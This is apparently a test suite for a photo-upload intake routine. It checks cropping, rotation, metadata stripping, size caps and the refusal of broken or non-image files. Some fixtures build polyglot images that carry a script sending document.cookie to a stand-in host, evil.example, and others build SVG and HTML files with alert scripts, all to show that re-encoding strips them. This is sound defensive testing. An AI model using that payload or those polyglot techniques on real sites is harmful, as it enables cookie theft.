import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import zlib from 'node:zlib'
import sharp from 'sharp'
import { intakePhoto, type IntakeLimits } from '../src/photos/intake.js'

/** The spec's numbers, written out here rather than read from the code under test. */
const LIMITS: IntakeLimits = {
  maxBytes: 2 * 1024 * 1024,
  maxPixels: 4_000_000,
  storedSide: 320,
  storedMaxBytes: 64 * 1024,
}

// ── Fixtures, built here from a few bytes or with the image library ──────────

/** A picture of one flat colour. */
function flat(width: number, height: number, background = { r: 120, g: 80, b: 40 }) {
  return sharp({ create: { width, height, channels: 3, background } })
}

const jpeg = (width: number, height: number) => flat(width, height).jpeg().toBuffer()
const png = (width: number, height: number) => flat(width, height).png().toBuffer()

/** Bytes that look like nothing, the same on every run. */
function noiseBytes(length: number, seed = 1): Buffer {
  const out = Buffer.alloc(length)
  let state = seed
  for (let i = 0; i < length; i++) {
    state = (state * 1103515245 + 12345) & 0x7fffffff
    out[i] = state >> 16
  }
  return out
}

/** A JPEG with detail in every block, so cutting it short loses picture data. */
function noisyJpeg(width: number, height: number) {
  return sharp(noiseBytes(width * height * 3), { raw: { width, height, channels: 3 } }).jpeg({ quality: 90 }).toBuffer()
}

/** What the stored picture is, read back from its bytes. */
const inspect = (bytes: Buffer) => sharp(bytes).metadata()

describe('photo intake', () => {
  describe('accepts', () => {
    it('a JPEG whose data ends early but is closed properly, which the decoder only warns about', async () => {
      // "Corrupt JPEG data: premature end of data segment": a warning to libjpeg, not an error.
      // With failOn 'warning' this was refused. The tail of the picture is filled in.
      const whole = await noisyJpeg(200, 200)
      const closedEarly = Buffer.concat([whole.subarray(0, 20000), Buffer.from([0xff, 0xd9])])

      const result = await intakePhoto(closedEarly, 'image/jpeg', LIMITS)

      assert.ok(result.ok)
      assert.equal((await inspect(result.jpeg)).format, 'jpeg')
    })

    it('a JPEG with junk after its end marker', async () => {
      const result = await intakePhoto(Buffer.concat([await noisyJpeg(200, 200), noiseBytes(300)]), 'image/jpeg', LIMITS)

      assert.ok(result.ok)
    })

    it('a plain JPEG, as a JPEG', async () => {
      const result = await intakePhoto(await jpeg(200, 200), 'image/jpeg', LIMITS)

      assert.ok(result.ok)
      const meta = await inspect(result.jpeg)
      assert.equal(meta.format, 'jpeg')
      assert.equal(result.width, 200)
      assert.equal(result.height, 200)
    })

    it('a plain PNG, as a JPEG', async () => {
      const result = await intakePhoto(await png(200, 200), 'image/png', LIMITS)

      assert.ok(result.ok)
      assert.equal((await inspect(result.jpeg)).format, 'jpeg')
    })

    it('a picture that is not square, cropped square about its centre', async () => {
      // Red | green | blue in three columns: a centred square keeps only the green.
      const raw = Buffer.alloc(300 * 100 * 3)
      for (let x = 0; x < 300; x++) {
        for (let y = 0; y < 100; y++) {
          raw[(y * 300 + x) * 3 + (x < 100 ? 0 : x < 200 ? 1 : 2)] = 255
        }
      }
      const wide = await sharp(raw, { raw: { width: 300, height: 100, channels: 3 } }).png().toBuffer()

      const result = await intakePhoto(wide, 'image/png', LIMITS)

      assert.ok(result.ok)
      assert.deepEqual([result.width, result.height], [100, 100])
      const stats = await sharp(result.jpeg).stats()
      const [r, g, b] = stats.channels.map((c) => c.mean)
      assert.ok(g > 200 && r < 40 && b < 40, `expected only the green column, got ${[r, g, b]}`)
    })

    it('a JPEG that asks to be rotated, upright', async () => {
      // Stored with a dark top half and a light bottom half, and orientation 6:
      // "turn me a quarter clockwise". Upright, the dark half is on the right.
      const raw = Buffer.alloc(128 * 128 * 3)
      raw.fill(255, (128 * 128 * 3) / 2)
      const sideways = await sharp(raw, { raw: { width: 128, height: 128, channels: 3 } })
        .withMetadata({ orientation: 6 })
        .jpeg()
        .toBuffer()
      assert.equal((await inspect(sideways)).orientation, 6, 'the fixture asks to be rotated')

      const result = await intakePhoto(sideways, 'image/jpeg', LIMITS)

      assert.ok(result.ok)
      const meta = await inspect(result.jpeg)
      assert.ok(!meta.orientation || meta.orientation === 1, 'nothing left to rotate')
      const { data } = await sharp(result.jpeg).raw().toBuffer({ resolveWithObject: true })
      const at = (x: number, y: number) => data[(y * meta.width + x) * 3]
      assert.ok(at(16, 64) > 200, 'the left half is light')
      assert.ok(at(112, 64) < 50, 'the right half is dark')
    })

    it('a PNG with transparency, flattened onto white', async () => {
      const clear = await sharp({
        create: { width: 100, height: 100, channels: 4, background: { r: 0, g: 0, b: 0, alpha: 0 } },
      })
        .png()
        .toBuffer()

      const result = await intakePhoto(clear, 'image/png', LIMITS)

      assert.ok(result.ok)
      const meta = await inspect(result.jpeg)
      assert.equal(meta.hasAlpha, false)
      const stats = await sharp(result.jpeg).stats()
      for (const channel of stats.channels) assert.ok(channel.mean > 250, `expected white, got ${channel.mean}`)
    })

    it('a picture larger than the stored size, scaled down to it', async () => {
      const result = await intakePhoto(await jpeg(1000, 600), 'image/jpeg', LIMITS)

      assert.ok(result.ok)
      assert.deepEqual([result.width, result.height], [320, 320])
      const meta = await inspect(result.jpeg)
      assert.deepEqual([meta.width, meta.height], [320, 320])
    })

    it('a picture smaller than the stored size, at its own size', async () => {
      const result = await intakePhoto(await jpeg(100, 140), 'image/jpeg', LIMITS)

      assert.ok(result.ok)
      const meta = await inspect(result.jpeg)
      assert.deepEqual([meta.width, meta.height], [100, 100])
    })
  })

  describe('stores every accepted picture as a JPEG in sRGB with no metadata', () => {
    const assertClean = async (stored: Buffer) => {
      const meta = await inspect(stored)
      assert.equal(meta.format, 'jpeg')
      assert.equal(meta.space, 'srgb')
      assert.equal(meta.channels, 3)
      assert.equal(meta.exif, undefined, 'no EXIF')
      assert.equal(meta.icc, undefined, 'no colour profile')
      assert.equal(meta.xmp, undefined, 'no XMP')
      assert.equal(meta.iptc, undefined, 'no IPTC')
    }

    it('a camera photo carrying where it was taken comes out carrying nothing', async () => {
      const located = await flat(200, 200)
        .withExif({ IFD3: { GPSLatitudeRef: 'N', GPSLatitude: '51/1 30/1 1234/100' } })
        .withIccProfile('p3')
        .jpeg()
        .toBuffer()
      const before = await inspect(located)
      assert.ok(before.exif?.includes('N\0'), 'the fixture carries a camera position')
      assert.ok(before.icc, 'the fixture carries a colour profile')

      const result = await intakePhoto(located, 'image/jpeg', LIMITS)

      assert.ok(result.ok)
      await assertClean(result.jpeg)
    })

    it('a greyscale PNG comes out in colour sRGB', async () => {
      const grey = await flat(100, 100).greyscale().toColourspace('b-w').png().toBuffer()
      assert.equal((await inspect(grey)).channels, 1, 'the fixture is one channel')

      const result = await intakePhoto(grey, 'image/png', LIMITS)

      assert.ok(result.ok)
      await assertClean(result.jpeg)
    })
  })

  describe('enforces the stored size', () => {
    /** The worst case for a JPEG: pure noise, at exactly the stored size. */
    const noisePicture = () =>
      sharp(noiseBytes(320 * 320 * 3), { raw: { width: 320, height: 320, channels: 3 } }).png().toBuffer()

    it('the worst case, a picture of pure noise, comes out within 64 KB', async () => {
      const result = await intakePhoto(await noisePicture(), 'image/png', LIMITS)

      assert.ok(result.ok)
      assert.ok(result.jpeg.length <= 64 * 1024, `${result.jpeg.length} bytes`)
    })

    it('a picture over the cap at the usual quality is encoded once more, smaller, and kept', async () => {
      // Noise comes out near 55 KB at the usual quality and near 35 KB at the retry's.
      const cap = 45_000

      const result = await intakePhoto(await noisePicture(), 'image/png', { ...LIMITS, storedMaxBytes: cap })

      assert.ok(result.ok)
      assert.ok(result.jpeg.length <= cap, `${result.jpeg.length} bytes`)
    })

    it('a picture still over the cap after the retry is refused as unreadable', async () => {
      assert.deepEqual(await intakePhoto(await noisePicture(), 'image/png', { ...LIMITS, storedMaxBytes: 20_000 }), {
        ok: false,
        code: 'unreadable',
      })
    })
  })

  describe('re-encodes away anything hidden in an accepted file', () => {
    const SCRIPT = '<script>fetch("https://evil.example/"+document.cookie)</script>'

    it('a JPEG with a script appended after its end', async () => {
      const polyglot = Buffer.concat([await jpeg(100, 100), Buffer.from(SCRIPT)])

      const result = await intakePhoto(polyglot, 'image/jpeg', LIMITS)

      assert.ok(result.ok)
      assert.ok(!result.jpeg.includes('<script'), 'none of the appended bytes come out')
    })

    it('a PNG with markup in a text chunk', async () => {
      const tagged = await flat(100, 100)
        .png()
        .withMetadata()
        .toBuffer()
      // Splice a tEXt chunk in straight after the header chunk (8 + 25 bytes in).
      const body = Buffer.from(`Comment\0${SCRIPT}`, 'latin1')
      const type = Buffer.from('tEXt', 'ascii')
      const length = Buffer.alloc(4)
      length.writeUInt32BE(body.length)
      const crc = Buffer.alloc(4)
      crc.writeUInt32BE(zlib.crc32(Buffer.concat([type, body])))
      const withText = Buffer.concat([tagged.subarray(0, 33), length, type, body, crc, tagged.subarray(33)])
      assert.ok((await inspect(withText)).comments?.some((c) => c.text.includes('<script')), 'the fixture carries it')

      const result = await intakePhoto(withText, 'image/png', LIMITS)

      assert.ok(result.ok)
      assert.ok(!result.jpeg.includes('<script'), 'none of the markup comes out')
    })
  })

  describe('refuses as unreadable', () => {
    it('a JPEG cut off halfway', async () => {
      const whole = await flat(400, 400).jpeg({ quality: 95 }).toBuffer()
      const half = whole.subarray(0, Math.floor(whole.length / 2))

      assert.deepEqual(await intakePhoto(half, 'image/jpeg', LIMITS), { ok: false, code: 'unreadable' })
    })

    it('a JPEG cut off partway through its picture data', async () => {
      const whole = await noisyJpeg(200, 200)

      assert.deepEqual(await intakePhoto(whole.subarray(0, Math.floor(whole.length * 0.6)), 'image/jpeg', LIMITS), {
        ok: false,
        code: 'unreadable',
      })
    })

    it('a PNG cut off halfway', async () => {
      const raw = Buffer.alloc(200 * 200 * 3)
      for (let i = 0; i < raw.length; i++) raw[i] = (i * 7919) % 251
      const whole = await sharp(raw, { raw: { width: 200, height: 200, channels: 3 } }).png().toBuffer()
      const half = whole.subarray(0, Math.floor(whole.length / 2))

      assert.deepEqual(await intakePhoto(half, 'image/png', LIMITS), { ok: false, code: 'unreadable' })
    })

    it('a JPEG signature followed by noise', async () => {
      const noise = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff]), noiseBytes(4000)])

      assert.deepEqual(await intakePhoto(noise, 'image/jpeg', LIMITS), { ok: false, code: 'unreadable' })
    })

    it('a PNG signature followed by noise', async () => {
      const noise = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), noiseBytes(4000)])

      assert.deepEqual(await intakePhoto(noise, 'image/png', LIMITS), { ok: false, code: 'unreadable' })
    })
  })

  describe('refuses on size', () => {
    it('one byte over the upload cap', async () => {
      const over = Buffer.alloc(LIMITS.maxBytes + 1)
      ;(await jpeg(100, 100)).copy(over)

      assert.deepEqual(await intakePhoto(over, 'image/jpeg', LIMITS), { ok: false, code: 'too-many-bytes' })
    })

    it('a small file whose header declares more pixels than the cap, without decoding it', async () => {
      // A PNG whose header says 2001 x 2000 and whose picture data is empty. Decoding it
      // would fail as unreadable; refusing it on pixels shows it never was decoded.
      const chunk = (name: string, body: Buffer) => {
        const type = Buffer.from(name, 'ascii')
        const length = Buffer.alloc(4)
        length.writeUInt32BE(body.length)
        const crc = Buffer.alloc(4)
        crc.writeUInt32BE(zlib.crc32(Buffer.concat([type, body])))
        return Buffer.concat([length, type, body, crc])
      }
      const ihdr = Buffer.alloc(13)
      ihdr.writeUInt32BE(2001, 0)
      ihdr.writeUInt32BE(2000, 4)
      ihdr.set([8, 2, 0, 0, 0], 8) // 8-bit RGB, no interlace
      const headerOnly = Buffer.concat([
        Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
        chunk('IHDR', ihdr),
        chunk('IDAT', Buffer.alloc(0)),
        chunk('IEND', Buffer.alloc(0)),
      ])
      assert.ok(headerOnly.length < 100)
      await assert.rejects(sharp(headerOnly).raw().toBuffer(), 'the fixture cannot be decoded')

      assert.deepEqual(await intakePhoto(headerOnly, 'image/png', LIMITS), { ok: false, code: 'too-many-pixels' })
    })

    it('a picture with a side under 64 pixels', async () => {
      assert.deepEqual(await intakePhoto(await jpeg(63, 400), 'image/jpeg', LIMITS), {
        ok: false,
        code: 'too-small',
      })
    })

    it('but not a picture exactly 64 pixels a side', async () => {
      const result = await intakePhoto(await png(64, 64), 'image/png', LIMITS)

      assert.ok(result.ok)
      assert.deepEqual([result.width, result.height], [64, 64])
    })
  })

  describe('refuses as a mismatch', () => {
    it('a PNG declared as a JPEG', async () => {
      assert.deepEqual(await intakePhoto(await png(100, 100), 'image/jpeg', LIMITS), {
        ok: false,
        code: 'type-mismatch',
      })
    })

    it('a JPEG declared as a PNG', async () => {
      assert.deepEqual(await intakePhoto(await jpeg(100, 100), 'image/png', LIMITS), {
        ok: false,
        code: 'type-mismatch',
      })
    })
  })

  describe('refuses as not a JPEG or PNG, whatever it was declared as', () => {
    const text = (s: string) => Buffer.from(s, 'utf8')
    const cases: Array<[string, () => Promise<Buffer> | Buffer]> = [
      ['a GIF', () => flat(100, 100).gif().toBuffer()],
      ['a WebP', () => flat(100, 100).webp().toBuffer()],
      ['an SVG', () => text('<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><script>alert(1)</script></svg>')],
      ['an HTML page', () => text('<!doctype html><html><body><script>alert(1)</script></body></html>')],
      ['a PDF', () => text('%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF')],
      ['an empty body', () => Buffer.alloc(0)],
      ['plain text', () => text('just some words, not a picture')],
    ]
    for (const [name, make] of cases) {
      it(`${name}, declared as a JPEG`, async () => {
        assert.deepEqual(await intakePhoto(await make(), 'image/jpeg', LIMITS), {
          ok: false,
          code: 'not-jpeg-or-png',
        })
      })
    }
  })
})
